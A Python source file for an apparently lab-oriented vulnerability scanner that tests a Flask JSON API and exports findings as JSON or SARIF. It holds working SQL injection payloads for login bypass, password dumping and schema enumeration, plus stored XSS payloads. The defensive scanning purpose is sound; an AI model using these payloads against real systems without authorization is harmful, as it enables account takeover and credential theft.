"""
vuln_scanner.py — Automated vulnerability scanner for Flask/JSON web apps.

Target-aware DAST tool that detects common OWASP Top 10 (2021) issues
in JSON-based APIs, including SQL Injection, Stored XSS, and cryptographic
failures. Findings are mapped to OWASP and CWE identifiers and can be
exported as either JSON or SARIF 2.1.0 for native integration with GitHub
Code Scanning, SIEMs, and CI/CD pipelines.

Author: Sebastián Rivera Valencia

Usage:
    python vuln_scanner.py
    python vuln_scanner.py --target http://127.0.0.1:5050
    python vuln_scanner.py --output report.json
    python vuln_scanner.py --sarif report.sarif
    python vuln_scanner.py --sarif report.sarif --fail-on-critical
"""

import argparse
import json
import sys
from datetime import datetime

import requests
from colorama import Fore, Style, init
from tabulate import tabulate

init(autoreset=True)

SCANNER_NAME = "vuln_scanner"
SCANNER_VERSION = "1.1.0"
SCANNER_INFO_URI = "https://github.com/SebastianRV22/web-security-toolkit"


class VulnerabilityScanner:
    """Target-aware vulnerability scanner for JSON-based web applications."""

    def __init__(self, target_url):
        self.target = target_url.rstrip("/")
        self.session = requests.Session()
        self.findings = []
        self.start_time = datetime.now()

    def banner(self):
        print(Fore.CYAN + "=" * 60)
        print(Fore.CYAN + f"   Web Application Vulnerability Scanner v{SCANNER_VERSION}")
        print(Fore.CYAN + "   Target: " + self.target)
        print(Fore.CYAN + "   Started: " + self.start_time.strftime("%Y-%m-%d %H:%M:%S"))
        print(Fore.CYAN + "=" * 60 + Style.RESET_ALL)
        print()

    def check_target_alive(self):
        try:
            r = self.session.get(self.target, timeout=5)
            if r.status_code == 200:
                print(Fore.GREEN + "[+] Target is alive (HTTP 200)" + Style.RESET_ALL)
                return True
            else:
                print(Fore.YELLOW + f"[!] Target returned HTTP {r.status_code}" + Style.RESET_ALL)
                return False
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"[-] Target unreachable: {e}" + Style.RESET_ALL)
            return False

    def test_sqli_login(self):
        print(Fore.CYAN + "\n[*] Testing: SQL Injection on /api/login" + Style.RESET_ALL)

        payloads = [
            {"name": "Auth bypass (boolean-based)", "username": "' OR '1'='1' -- ", "password": "anything", "expected_user": "alice"},
            {"name": "Admin login bypass (comment-based)", "username": "admin' -- ", "password": "anything", "expected_user": "admin"},
            {"name": "UNION-based fake admin", "username": "' UNION SELECT 1, 'pwned', 1 -- ", "password": "anything", "expected_user": "pwned"},
        ]

        endpoint = f"{self.target}/api/login"

        for p in payloads:
            try:
                r = self.session.post(endpoint, json={"username": p["username"], "password": p["password"]}, timeout=5)
            except requests.exceptions.RequestException as e:
                print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
                continue

            try:
                data = r.json()
            except ValueError:
                data = {}

            if r.status_code == 200 and data.get("username") == p["expected_user"]:
                print(Fore.RED + f"  [VULNERABLE] {p['name']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Payload: {p['username']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Logged in as: {data.get('username')}" + Style.RESET_ALL)
                self.findings.append({
                    "vulnerability": "SQL Injection (Authentication Bypass)",
                    "endpoint": "/api/login",
                    "severity": "Critical",
                    "owasp": "A03:2021 - Injection",
                    "cwe": "CWE-89",
                    "payload": p["username"],
                    "evidence": f"Logged in as '{data.get('username')}' without valid credentials",
                })
            else:
                print(Fore.GREEN + f"  [OK] {p['name']} - payload blocked" + Style.RESET_ALL)

    def test_sqli_search(self):
        print(Fore.CYAN + "\n[*] Testing: SQL Injection on /api/comments (search)" + Style.RESET_ALL)

        payloads = [
            {"name": "Dump user passwords (UNION)", "q": "%' UNION SELECT id, username, password, '' FROM users-- ", "detect": "S3cretAdmin!"},
            {"name": "Enumerate database schema (sqlite_master)", "q": "%' UNION SELECT 1, name, sql, '' FROM sqlite_master-- ", "detect": "CREATE TABLE"},
            {"name": "DB version fingerprinting", "q": "%' UNION SELECT 1, sqlite_version(), 'fingerprint', ''-- ", "detect": "fingerprint"},
        ]

        endpoint = f"{self.target}/api/comments"

        for p in payloads:
            try:
                r = self.session.get(endpoint, params={"q": p["q"]}, timeout=5)
            except requests.exceptions.RequestException as e:
                print(Fore.RED + f"  [-] Request failed: {e}" + Style.RESET_ALL)
                continue

            try:
                data = r.json()
            except ValueError:
                data = {}

            response_text = json.dumps(data)

            if r.status_code == 200 and p["detect"] in response_text:
                print(Fore.RED + f"  [VULNERABLE] {p['name']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Payload: {p['q']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Leaked data contains: '{p['detect']}'" + Style.RESET_ALL)

                if p["detect"] == "S3cretAdmin!":
                    leaked = [
                        {"user": c.get("username"), "password": c.get("body")}
                        for c in data.get("comments", [])
                        if c.get("body") in ("password123", "hunter2", "S3cretAdmin!")
                    ]
                    for entry in leaked:
                        print(Fore.MAGENTA + f"      Leaked credential: {entry['user']} / {entry['password']}" + Style.RESET_ALL)

                self.findings.append({
                    "vulnerability": "SQL Injection (UNION-based data extraction)",
                    "endpoint": "/api/comments?q=",
                    "severity": "Critical",
                    "owasp": "A03:2021 - Injection",
                    "cwe": "CWE-89",
                    "payload": p["q"],
                    "evidence": f"Successfully extracted data matching '{p['detect']}'",
                })
            else:
                print(Fore.GREEN + f"  [OK] {p['name']} - payload blocked" + Style.RESET_ALL)

    def test_stored_xss(self):
        print(Fore.CYAN + "\n[*] Testing: Stored XSS on /api/comments (POST)" + Style.RESET_ALL)

        throwaway_user = f"scanner_{int(datetime.now().timestamp())}"
        throwaway_pass = "scanner123"
        try:
            reg = self.session.post(
                f"{self.target}/api/register",
                json={"username": throwaway_user, "password": throwaway_pass},
                timeout=5,
            )
            if reg.status_code != 200:
                print(Fore.RED + f"  [-] Register failed (HTTP {reg.status_code}). Skipping XSS test." + Style.RESET_ALL)
                return
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"  [-] Register error: {e}. Skipping XSS test." + Style.RESET_ALL)
            return

        try:
            login = self.session.post(
                f"{self.target}/api/login",
                json={"username": throwaway_user, "password": throwaway_pass},
                timeout=5,
            )
            token = login.json().get("token")
        except (requests.exceptions.RequestException, ValueError):
            print(Fore.RED + "  [-] Login failed after register. Skipping XSS test." + Style.RESET_ALL)
            return

        if not token:
            print(Fore.RED + "  [-] No token received from login. Skipping XSS test." + Style.RESET_ALL)
            return

        print(Fore.BLUE + f"  [i] Scanner authenticated as '{throwaway_user}' (token obtained)." + Style.RESET_ALL)

        payloads = [
            {"name": "Classic <script> injection", "body": "<script>alert('XSS-script')</script>", "marker": "<script>alert('XSS-script')</script>"},
            {"name": "Image tag with onerror handler", "body": "<img src=x onerror=\"alert('XSS-img')\">", "marker": "onerror=\"alert('XSS-img')\""},
            {"name": "SVG-based XSS", "body": "<svg onload=\"alert('XSS-svg')\"></svg>", "marker": "onload=\"alert('XSS-svg')\""},
        ]

        endpoint = f"{self.target}/api/comments"

        for p in payloads:
            try:
                post_resp = self.session.post(endpoint, json={"token": token, "body": p["body"]}, timeout=5)
            except requests.exceptions.RequestException as e:
                print(Fore.RED + f"  [-] POST failed: {e}" + Style.RESET_ALL)
                continue

            if post_resp.status_code != 200:
                print(Fore.YELLOW + f"  [!] {p['name']}: comment rejected (HTTP {post_resp.status_code})" + Style.RESET_ALL)
                continue

            try:
                get_resp = self.session.get(endpoint, timeout=5)
                comments = get_resp.json().get("comments", [])
            except (requests.exceptions.RequestException, ValueError):
                print(Fore.RED + f"  [-] Could not retrieve comments." + Style.RESET_ALL)
                continue

            stored_bodies = [c.get("body", "") for c in comments]

            if any(p["marker"] in body for body in stored_bodies):
                print(Fore.RED + f"  [VULNERABLE] {p['name']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Payload: {p['body']}" + Style.RESET_ALL)
                print(Fore.YELLOW + f"    Stored verbatim - will execute on any client viewing the page" + Style.RESET_ALL)

                self.findings.append({
                    "vulnerability": "Stored Cross-Site Scripting (XSS)",
                    "endpoint": "/api/comments (POST)",
                    "severity": "High",
                    "owasp": "A03:2021 - Injection",
                    "cwe": "CWE-79",
                    "payload": p["body"],
                    "evidence": "Payload retrieved unescaped from /api/comments after POST",
                })
            else:
                print(Fore.GREEN + f"  [OK] {p['name']} - payload escaped or rejected" + Style.RESET_ALL)

    def test_plaintext_passwords(self):
        """Verify that passwords are stored in plaintext (no hashing)."""
        print(Fore.CYAN + "\n[*] Testing: Plaintext password storage" + Style.RESET_ALL)

        payload = "%' UNION SELECT id, username, password, '' FROM users-- "
        try:
            r = self.session.get(f"{self.target}/api/comments", params={"q": payload}, timeout=5)
            data = r.json()
        except (requests.exceptions.RequestException, ValueError):
            print(Fore.RED + "  [-] Could not retrieve user data." + Style.RESET_ALL)
            return

        known_plaintext = ["password123", "hunter2", "S3cretAdmin!"]
        leaked_in_clear = []

        for comment in data.get("comments", []):
            body = comment.get("body", "")
            if body in known_plaintext:
                leaked_in_clear.append({"user": comment.get("username"), "password": body})

        if leaked_in_clear:
            print(Fore.RED + "  [VULNERABLE] Passwords are stored in plaintext (no hashing)" + Style.RESET_ALL)
            print(Fore.YELLOW + f"    Recovered {len(leaked_in_clear)} plaintext credentials:" + Style.RESET_ALL)
            for entry in leaked_in_clear:
                print(Fore.MAGENTA + f"      {entry['user']} : {entry['password']}" + Style.RESET_ALL)

            self.findings.append({
                "vulnerability": "Plaintext Password Storage",
                "endpoint": "users table (SQLite)",
                "severity": "Critical",
                "owasp": "A02:2021 - Cryptographic Failures",
                "cwe": "CWE-256",
                "payload": "N/A (storage-layer flaw)",
                "evidence": f"Recovered {len(leaked_in_clear)} plaintext credentials directly from the users table",
            })
        else:
            print(Fore.GREEN + "  [OK] Passwords appear to be hashed" + Style.RESET_ALL)

    def print_summary(self):
        """Print a final summary table of all findings."""
        print(Fore.CYAN + "\n" + "=" * 60)
        print(Fore.CYAN + "   SCAN SUMMARY")
        print(Fore.CYAN + "=" * 60 + Style.RESET_ALL)

        if not self.findings:
            print(Fore.GREEN + "  No vulnerabilities found." + Style.RESET_ALL)
            return

        rows = []
        for i, f in enumerate(self.findings, start=1):
            severity = f["severity"]
            if severity == "Critical":
                sev_colored = Fore.RED + severity + Style.RESET_ALL
            elif severity == "High":
                sev_colored = Fore.MAGENTA + severity + Style.RESET_ALL
            else:
                sev_colored = Fore.YELLOW + severity + Style.RESET_ALL

            rows.append([i, f["vulnerability"][:40], f["endpoint"][:25], sev_colored, f["owasp"][:25], f["cwe"]])

        headers = ["#", "Vulnerability", "Endpoint", "Severity", "OWASP", "CWE"]
        print(tabulate(rows, headers=headers, tablefmt="grid"))

        critical = sum(1 for f in self.findings if f["severity"] == "Critical")
        high = sum(1 for f in self.findings if f["severity"] == "High")
        print()
        print(Fore.RED + f"  Critical: {critical}" + Style.RESET_ALL)
        print(Fore.MAGENTA + f"  High:     {high}" + Style.RESET_ALL)
        print(Fore.CYAN + f"  Total:    {len(self.findings)}" + Style.RESET_ALL)

    def export_json(self, filepath):
        """Export findings to a JSON file (custom format)."""
        report = {
            "scanner": f"Web Application Vulnerability Scanner v{SCANNER_VERSION}",
            "target": self.target,
            "scan_started": self.start_time.isoformat(),
            "scan_finished": datetime.now().isoformat(),
            "total_findings": len(self.findings),
            "findings": self.findings,
        }
        try:
            with open(filepath, "w", encoding="utf-8") as fh:
                json.dump(report, fh, indent=2, ensure_ascii=False)
            print(Fore.GREEN + f"\n[+] JSON report saved to: {filepath}" + Style.RESET_ALL)
        except OSError as e:
            print(Fore.RED + f"\n[-] Could not write JSON report: {e}" + Style.RESET_ALL)

    # ----------------------------------------
    # SARIF 2.1.0 export (OASIS standard)
    # ----------------------------------------
    def _severity_to_sarif_level(self, severity):
        """Map internal severity to SARIF level (error/warning/note)."""
        mapping = {
            "Critical": "error",
            "High": "error",
            "Medium": "warning",
            "Low": "note",
        }
        return mapping.get(severity, "warning")

    def _severity_to_sarif_rank(self, severity):
        """Map severity to a numeric rank (0.0-100.0) used by GitHub for sorting."""
        mapping = {
            "Critical": 95.0,
            "High": 80.0,
            "Medium": 50.0,
            "Low": 20.0,
        }
        return mapping.get(severity, 50.0)

    def _build_sarif_rules(self):
        """Build the unique set of SARIF rules (one per CWE encountered)."""
        seen = {}
        for f in self.findings:
            rule_id = f["cwe"]
            if rule_id in seen:
                continue
            cwe_number = rule_id.replace("CWE-", "")
            seen[rule_id] = {
                "id": rule_id,
                "name": f["vulnerability"].replace(" ", "").replace("(", "").replace(")", ""),
                "shortDescription": {"text": f["vulnerability"]},
                "fullDescription": {
                    "text": f"{f['vulnerability']} - Mapped to {f['owasp']}"
                },
                "helpUri": f"https://cwe.mitre.org/data/definitions/{cwe_number}.html",
                "properties": {
                    "tags": ["security", f["owasp"].split(" - ")[0]],
                    "precision": "high",
                    "security-severity": str(self._severity_to_sarif_rank(f["severity"])),
                }
            }
        return list(seen.values())

    def export_sarif(self, filepath):
        """Export findings in SARIF 2.1.0 format (OASIS standard).

        The resulting file is compatible with GitHub Code Scanning and any
        SARIF-compliant SIEM or DevSecOps tool.
        """
        rules = self._build_sarif_rules()

        results = []
        for f in self.findings:
            results.append({
                "ruleId": f["cwe"],
                "level": self._severity_to_sarif_level(f["severity"]),
                "rank": self._severity_to_sarif_rank(f["severity"]),
                "message": {
                    "text": f"{f['vulnerability']} on {f['endpoint']}. {f['evidence']}."
                },
                "locations": [{
                    "physicalLocation": {
                        "artifactLocation": {
                            "uri": f"{self.target}{f['endpoint']}",
                            "uriBaseId": "%SRCROOT%"
                        }
                    }
                }],
                "properties": {
                    "owasp": f["owasp"],
                    "severity": f["severity"],
                    "payload": f["payload"],
                }
            })

        sarif = {
            "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
            "version": "2.1.0",
            "runs": [{
                "tool": {
                    "driver": {
                        "name": SCANNER_NAME,
                        "version": SCANNER_VERSION,
                        "informationUri": SCANNER_INFO_URI,
                        "rules": rules,
                    }
                },
                "invocations": [{
                    "executionSuccessful": True,
                    "startTimeUtc": self.start_time.strftime("%Y-%m-%dT%H:%M:%SZ"),
                    "endTimeUtc": datetime.utcnow().strftime("%Y-%m-%dT%H:%M:%SZ"),
                }],
                "results": results,
            }]
        }

        try:
            with open(filepath, "w", encoding="utf-8") as fh:
                json.dump(sarif, fh, indent=2, ensure_ascii=False)
            print(Fore.GREEN + f"\n[+] SARIF report saved to: {filepath}" + Style.RESET_ALL)
            print(Fore.CYAN + "    Upload to GitHub Code Scanning via GitHub Actions:" + Style.RESET_ALL)
            print(Fore.CYAN + "      uses: github/codeql-action/upload-sarif@v3" + Style.RESET_ALL)
        except OSError as e:
            print(Fore.RED + f"\n[-] Could not write SARIF report: {e}" + Style.RESET_ALL)


def parse_args():
    parser = argparse.ArgumentParser(
        description="Automated vulnerability scanner for Flask/JSON web applications.",
        epilog="Findings can be exported as custom JSON (--output) or SARIF 2.1.0 (--sarif) for GitHub Code Scanning."
    )
    parser.add_argument("--target", default="http://127.0.0.1:5050",
                        help="Target URL (default: http://127.0.0.1:5050)")
    parser.add_argument("--output", default=None,
                        help="Save findings to this JSON file (custom format)")
    parser.add_argument("--sarif", default=None,
                        help="Save findings in SARIF 2.1.0 format (for GitHub Code Scanning)")
    parser.add_argument("--fail-on-critical", action="store_true",
                        help="Exit with code 2 if any Critical finding is detected (useful for CI/CD)")
    return parser.parse_args()


def main():
    args = parse_args()
    scanner = VulnerabilityScanner(args.target)
    scanner.banner()

    if not scanner.check_target_alive():
        print(Fore.RED + "[-] Aborting scan. Make sure the target application is running." + Style.RESET_ALL)
        sys.exit(1)

    scanner.test_sqli_login()
    scanner.test_sqli_search()
    scanner.test_stored_xss()
    scanner.test_plaintext_passwords()
    scanner.print_summary()

    if args.output:
        scanner.export_json(args.output)

    if args.sarif:
        scanner.export_sarif(args.sarif)

    if args.fail_on_critical:
        critical_count = sum(1 for f in scanner.findings if f["severity"] == "Critical")
        if critical_count > 0:
            print(Fore.RED + f"\n[!] {critical_count} Critical finding(s) detected. Exiting with code 2." + Style.RESET_ALL)
            sys.exit(2)


if __name__ == "__main__":
    main()
